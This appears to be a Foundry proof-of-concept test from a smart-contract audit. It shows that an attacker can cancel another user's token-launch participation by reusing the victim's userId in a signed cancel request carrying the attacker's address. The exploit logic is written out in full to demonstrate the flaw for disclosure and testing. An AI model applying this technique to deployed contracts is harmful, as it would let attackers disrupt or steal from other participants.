// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";
import "../Launch.Participate.t.sol";

contract Exploit_378_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _victim(user1);
        _protocol(address(launch));

        _setupLaunchGroup();
        _createVictimParticipation();

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        bytes32 victimUserId = info.userId;

        // Attacker obtains a backend signature for their own cancel request
        // (userAddress = attacker), but reuses the victim's userId/participationId.
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: testLaunchParticipationId,
            userId: victimUserId,
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        bool ok;
        try launch.cancelParticipation(req, sig) {
            ok = true;
        } catch {
            ok = false;
        }

        assertTrue(ok, "attacker could not cancel victim participation");
        ParticipationInfo memory afterInfo = launch.getParticipationInfo(testLaunchParticipationId);
        assertEq(afterInfo.tokenAmount, 0, "victim participation not canceled");
    }

    function _createVictimParticipation() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }
}
